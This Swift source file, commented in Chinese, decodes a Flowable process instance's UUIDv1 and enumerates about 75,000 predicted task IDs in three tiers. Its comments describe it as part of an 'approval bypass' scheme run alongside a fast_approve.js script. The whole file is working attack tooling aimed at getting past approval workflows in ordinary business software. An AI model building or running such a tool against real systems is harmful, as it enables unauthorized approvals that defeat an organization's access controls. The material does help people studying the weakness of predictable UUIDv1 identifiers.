import Foundation

/// B 方案：由 processInstanceId（UUIDv1）预测 Flowable 任务 taskId。
///
/// 依据《B方案-UUIDv1预测审批绕过-详细文档.md》：
/// - 解码 processInstanceId 得到生成毫秒 M、subtick S = (ts - EPOCH) % 10000、node（MAC）与 clockSeq；
/// - 候选 subtick = (S + N) mod 256（N 为 PID 与目标任务之间生成的 UUID 数）；
/// - 候选时间戳 = (M + dm) * 10000 + EPOCH + 候选 subtick；
/// - 三层枚举：
///   - A 层：dm 10...200，N = 46（每毫秒 1 个，共 191）；
///   - B 层：dm 10...200，N 20...90（剔除 46，共 70 × 191 = 13,370）；
///   - C 层：dm 10...250，subtick 0...255 全扫（共 241 × 256 = 61,696）。
struct UUIDv1Candidate: Sendable, Equatable {
    /// 层级标识："A" / "B" / "C"。
    let tier: String
    /// 毫秒偏移 dm。
    let dm: Int
    /// 其间生成的 UUID 数 N（C 层为 nil）。
    let n: Int?
    /// 候选 subtick（0...255）。
    let tick: Int
    /// 候选 taskId（UUIDv1 字符串）。
    let taskId: String
    /// 全局序号（从 1 开始）。
    let sequence: Int
}

struct UUIDv1TierInfo: Identifiable, Sendable, Equatable {
    let id: String
    let title: String
    let detail: String
    let count: Int
}

struct UUIDv1CandidateGenerator: Sendable {
    static let epoch: UInt64 = 0x01b2_1dd2_1381_4000
    static let tierAN = 46
    static let tierADm = 10...200
    static let tierBNRange = 20...90
    static let tierBDm = 10...200
    static let tierCDm = 10...250
    static let tierCSubticks = 256
    /// 文档建议并发不超过 20；fast_approve.js 实测并发 16。
    static let concurrency = 16

    let processInstanceId: String
    let timestamp: UInt64
    let node: String
    let clockSeq: String
    let unixMilliseconds: UInt64
    let subTick: Int
    let tierACount: Int
    let tierBCount: Int
    let tierCCount: Int
    let total: Int

    init?(processInstanceId: String) {
        let normalized = processInstanceId.lowercased()
        let hex = normalized.replacingOccurrences(of: "-", with: "")
        guard hex.count == 32 else { return nil }
        let chars = Array(hex)
        // 版本位（第 13 个十六进制字符）必须为 1，否则不是 UUIDv1。
        guard chars[12] == "1" else { return nil }
        guard let timeLow = UInt64(String(chars[0..<8]), radix: 16),
              let timeMid = UInt64(String(chars[8..<12]), radix: 16),
              let timeHiRaw = UInt64(String(chars[12..<16]), radix: 16) else {
            return nil
        }
        let timeHi = timeHiRaw & 0x0fff
        let ts = (timeHi << 48) | (timeMid << 32) | timeLow
        guard ts > Self.epoch else { return nil }
        let delta = ts - Self.epoch

        self.processInstanceId = normalized
        self.timestamp = ts
        self.node = String(chars[20..<32])
        self.clockSeq = String(chars[16..<20])
        self.unixMilliseconds = delta / 10000
        self.subTick = Int(delta % 10000)

        let a = Self.tierADm.count
        let b = (Self.tierBNRange.count - 1) * Self.tierBDm.count
        let c = Self.tierCDm.count * Self.tierCSubticks
        self.tierACount = a
        self.tierBCount = b
        self.tierCCount = c
        self.total = a + b + c
    }

    var tiers: [UUIDv1TierInfo] {
        [
            UUIDv1TierInfo(
                id: "A",
                title: "A 层",
                detail: "dm 10–200 · N=46",
                count: tierACount
            ),
            UUIDv1TierInfo(
                id: "B",
                title: "B 层",
                detail: "dm 10–200 · N 20–90（除 46）",
                count: tierBCount
            ),
            UUIDv1TierInfo(
                id: "C",
                title: "C 层",
                detail: "dm 10–250 · subtick 0–255",
                count: tierCCount
            )
        ]
    }

    func tierTitle(at index: Int) -> String {
        if index < tierACount { return "A 层" }
        if index < tierACount + tierBCount { return "B 层" }
        return "C 层"
    }

    /// 第 index 个候选（0 开始），越界返回 nil。顺序与 fast_approve.js 一致：A → B → C。
    func candidate(at index: Int) -> UUIDv1Candidate? {
        guard index >= 0, index < total else { return nil }

        if index < tierACount {
            let dm = Self.tierADm.lowerBound + index
            let n = Self.tierAN
            let tick = (subTick + n) & 0xff
            return UUIDv1Candidate(
                tier: "A",
                dm: dm,
                n: n,
                tick: tick,
                taskId: makeTaskId(dm: dm, tick: tick),
                sequence: index + 1
            )
        }

        if index < tierACount + tierBCount {
            let j = index - tierACount
            let dmCount = Self.tierBDm.count
            let raw = j / dmCount
            var n = Self.tierBNRange.lowerBound + raw
            // 剔除 N=46（A 层已覆盖），保持 20...90 共 70 个取值。
            if n >= Self.tierAN { n += 1 }
            let dm = Self.tierBDm.lowerBound + (j % dmCount)
            let tick = (subTick + n) & 0xff
            return UUIDv1Candidate(
                tier: "B",
                dm: dm,
                n: n,
                tick: tick,
                taskId: makeTaskId(dm: dm, tick: tick),
                sequence: index + 1
            )
        }

        let k = index - tierACount - tierBCount
        let dm = Self.tierCDm.lowerBound + (k / Self.tierCSubticks)
        let tick = k % Self.tierCSubticks
        return UUIDv1Candidate(
            tier: "C",
            dm: dm,
            n: nil,
            tick: tick,
            taskId: makeTaskId(dm: dm, tick: tick),
            sequence: index + 1
        )
    }

    /// 由毫秒偏移与 subtick 生成候选 taskId。
    func makeTaskId(dm: Int, tick: Int) -> String {
        let ts = (unixMilliseconds + UInt64(dm)) * 10000 + Self.epoch + UInt64(tick)
        return Self.format(ts, node: node, clockSeq: clockSeq)
    }

    static func format(_ ts: UInt64, node: String, clockSeq: String) -> String {
        let low = ts & 0xffff_ffff
        let mid = (ts >> 32) & 0xffff
        let hi = (ts >> 48) & 0x0fff
        return "\(hex(low, width: 8))-\(hex(mid, width: 4))-1\(hex(hi, width: 3))-\(clockSeq)-\(node)"
    }

    private static func hex(_ value: UInt64, width: Int) -> String {
        let text = String(value, radix: 16)
        if text.count >= width { return text }
        return String(repeating: "0", count: width - text.count) + text
    }
}
